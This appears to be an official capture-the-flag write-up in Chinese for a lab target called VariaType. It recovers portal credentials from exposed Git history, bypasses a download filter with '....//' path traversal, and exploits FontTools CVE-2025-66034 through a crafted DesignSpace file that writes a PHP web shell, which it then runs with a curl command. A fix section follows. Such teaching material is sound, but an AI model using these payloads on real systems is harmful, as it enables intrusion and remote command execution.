# 字体交付 — 官方题解

## 环境与应用结构

VariaType 是一家字体工程工作室。公开站点提供 variable-font 生成服务，客户门户负责登录、查看项目交付和下载字体文件。两个入口由同一台 Nginx 提供服务，但分别使用不同的虚拟主机。

- http://variatype.test/：公开字体工作室与生成工具。
- http://portal.variatype.test/：客户验证门户。
- TCP/80：HTTP；TCP/22：OpenSSH。

将两个主机名都解析到靶机地址。初始阶段只需要通过 HTTP 访问业务；SSH 是后续本地账户和系统管理阶段的远程验证入口。

这是一个单目标 Debian 12 环境。Flask 负责公开生成服务，PHP-FPM 负责客户门户。两个应用共享交付目录，因此生成结果可以在客户门户中查看和下载。普通业务层是依据公开页面和已知行为独立重建的；第三方漏洞组件使用真实上游实现，不以模拟程序替代。

## 从公开业务到 Web 执行上下文

### 识别两个 Web 入口

先确认对外服务，再通过 Host header 区分两个虚拟主机：

~~~bash
$ nmap -sC -sV -p 22,80 <TARGET_IP>
22/tcp open  ssh
80/tcp open  http

$ curl -i -H 'Host: portal.variatype.test' http://<TARGET_IP>/
HTTP/1.1 200 OK
...
<title>Internal Validation Portal</title>
~~~

主站提供 variable-font generator；客户门户则提供登录、交付列表和文件下载。两者的业务关系比页面外观更重要：生成服务的输出会进入门户使用的交付目录。

### 从公开 Git 元数据恢复门户凭据

门户 Web 根目录没有禁止访问 Git 元数据。可以直接克隆公开仓库并检查认证文件的提交历史：

~~~bash
$ git clone http://portal.variatype.test/.git portal-source
$ git -C portal-source log --format=%s --all -- auth.php
fix: move portal credentials to protected configuration
feat: add gitbot validation account
feat: initial validation portal

$ git -C portal-source log --all -p -- auth.php
+    'gitbot' => 'MossyHarborSilverJuniperOrbitQuartz'
~~~

这里泄露的是历史提交中的旧凭据。当前版本的 auth.php 已经改为从文档根目录之外加载 bcrypt 密码哈希；因此，检查当前工作树与检查 Git 历史会得到不同结果。Git 对象不会因为后续提交删除了明文凭据就自动消失。文件读取漏洞仍处于 PHP-FPM 的权限范围内，因此该哈希文件本身也可能被读取；哈希不是明文密码，本 Lab 使用高熵口令，不能把它当作可直接登录的凭据。

使用历史记录中的凭据登录门户：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
  -d 'username=gitbot&password=MossyHarborSilverJuniperOrbitQuartz' \
  http://portal.variatype.test/
HTTP/1.1 302 Found
Location: /dashboard.php
~~~

登录后可以访问交付列表和文件下载功能。

### 文件下载处理中的路径边界

门户下载处理程序对用户提交的文件名执行一次字符串替换，然后将结果拼接到交付目录：

~~~php
$file = $_GET['f'] ?? '';
$file = str_replace('../', '', $file);
$filepath = __DIR__ . '/files/' . $file;
~~~

这不是路径规范化。相邻的点和斜杠可以在一次替换后重新形成目录跳转片段：

~~~bash
$ php -r '$p="....//"; echo str_replace("../", "", $p), PHP_EOL;'
../
~~~

因此，经过认证的下载功能不仅能访问交付文件，也可能读取 Web 进程有权限读取的其他文件。可先读取 Nginx 虚拟主机配置，确认门户文档根目录和 PHP 处理方式，再读取 Flask 应用源码，了解生成服务如何处理 DesignSpace 文件。

例如，下面的路径可用于读取 Flask 源码：

~~~bash
$ curl -sS -b cookies.txt --get \
  --data-urlencode 'f=....//....//....//....//....//opt/variatype/app.py' \
  http://portal.variatype.test/download.php
~~~

应用源码显示，上传处理程序会调用 FontTools 的 varLib CLI 处理 DesignSpace 文件，并把生成结果放入门户可访问的共享目录。

### FontTools 的任意文件写入

DesignSpace 是描述可变字体轴、源字体和输出文件的 XML 格式。应用把用户提交的 DesignSpace 交给 FontTools 4.50.0 的 varLib CLI。该版本的输出逻辑会读取 variable-font 的 filename，并将它与输出目录组合：

~~~python
filename = vf.filename if vf.filename is not None else vf.name + ".{ext}"
vf_name_to_output_path[vf.name] = os.path.join(output_dir, filename)
...
vf.save(output_path)
~~~

这里缺少对最终路径的目录约束。若 filename 是绝对路径，POSIX 的 os.path.join 会忽略前面的 output_dir；输出文件便可能离开临时工作目录。与此同时，DesignSpace 中的 labelname 内容会进入生成字体的名称数据。CVE-2025-66034 将这类 filename 处理和 XML 内容注入组合为任意文件写入问题。

本 Lab 中 Flask 进程以 variatype 身份运行，并且属于 www-data 组；门户交付目录允许该组写入。因而，攻击者可控制输出位置和输出内容，把生成结果写入门户文档根目录，并让 PHP-FPM 将其作为 PHP 文件处理。

测试所用 DesignSpace 的关键结构如下。为便于阅读，下面保留了实际测试使用的输出路径和 labelname 内容：

~~~xml
<variable-font name="VariaType"
               filename="/var/www/portal.variatype.test/public/variatype-shell.php">
  <axis-subsets>
    <axis-subset name="Weight"/>
  </axis-subsets>
</variable-font>

<labelname xml:lang="en"><![CDATA[
VariaType output: <?php echo shell_exec($_REQUEST["cmd"]);?>]]]]><![CDATA[>]]></labelname>
~~~

正常上传仍然使用真实的 TTF/OTF master fonts 和真实 FontTools 构建流程；漏洞来自 DesignSpace 元数据对输出路径和输出内容的控制，而不是一个测试专用上传接口。

生成文件通过门户虚拟主机交给 PHP-FPM 处理。执行身份可通过普通系统身份命令确认：

~~~bash
$ curl -sS -d 'cmd=id' http://portal.variatype.test/variatype-shell.php
VariaType output: uid=33(www-data) gid=33(www-data) groups=33(www-data)
~~~

因此，本阶段的知识问答答案是 PHP 请求处理进程的操作系统账户：www-data。注意它与 Flask 生成服务使用的 variatype 身份、以及门户中的 gitbot 业务账户都不是同一个身份。

**修复方式：** 升级到 FontTools 4.60.2 或更新版本；对 DesignSpace 中的输出文件名执行规范化，并在写入前验证最终路径仍位于专用工作目录中；拒绝绝对路径、目录跳转和符号链接逃逸。生成的字体文件应存放在不可执行的独立目录，不应让 Web 服务账户对 PHP 文档根目录拥有写权限。

参考：FontTools 官方安全公告 [GHSA-768j-98cg-p3fv / CVE-2025-66034](https://github.com/fonttools/fonttools/security/advisories/GHSA-768j-98cg-p3fv)。
